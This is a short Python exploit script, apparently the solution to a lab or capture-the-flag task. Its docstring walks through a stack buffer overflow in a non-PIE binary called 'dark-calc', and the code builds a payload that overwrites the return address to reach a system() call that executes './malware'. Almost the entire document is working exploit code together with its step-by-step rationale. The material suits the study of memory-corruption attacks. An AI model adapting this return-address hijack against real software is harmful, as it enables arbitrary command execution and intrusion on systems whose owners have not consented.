#!/usr/bin/env python3
"""Task: execute ./malware by hijacking dark-calc's return address.

Attack outline
--------------
* `dark-calc` is a non-PIE binary (code at fixed addresses).

* `input()` reads our string with `gets()` into a 16-byte stack buffer
  (`expression` at `rbp-0x10`) and then copies it with `strcpy()` into the
  global `command_buf` (0x6030d0).  The return address of `input` sits at
  `rbp+8`, i.e. 24 bytes after the start of `expression`.

* We overflow the buffer and set the return address to `eval+0x94`
  (0x401a6b), which is exactly:

      401a6b:  mov    edi, 0x6030d0      # rdi = command_buf
      401a70:  call   <system@plt>       # system(command_buf)

  `system()` therefore executes whatever string we planted in `command_buf`.

* The first 11 bytes of our input are `./malware;#`.  Because `strcpy` stops
  at the embedded NUL byte, `command_buf` becomes exactly `./malware;#`, so
  the shell runs `./malware` (the `#` comments out the trailing `))` that
  `eval` would normally have appended).

* Note: `gets()` reads raw bytes, so the embedded `\x00` is stored verbatim
  and does NOT terminate the overflowed write.
"""

import sys

COMMAND = b"./malware;#"              # 11 bytes, ends with ';' then '#' comment
EVAL_SYSTEM = 0x401A6B                 # mov edi, 0x6030d0 ; call system@plt

payload = (
    COMMAND
    + b"\x00"                              # stop strcpy right after the command
    + b"A" * (16 - len(COMMAND) - 1)       # pad `expression` up to 16 bytes
    + b"B" * 8                             # overwritten saved rbp (unused)
    + EVAL_SYSTEM.to_bytes(8, "little")    # overwritten return address
)

sys.stdout.buffer.write(payload + b"\n")
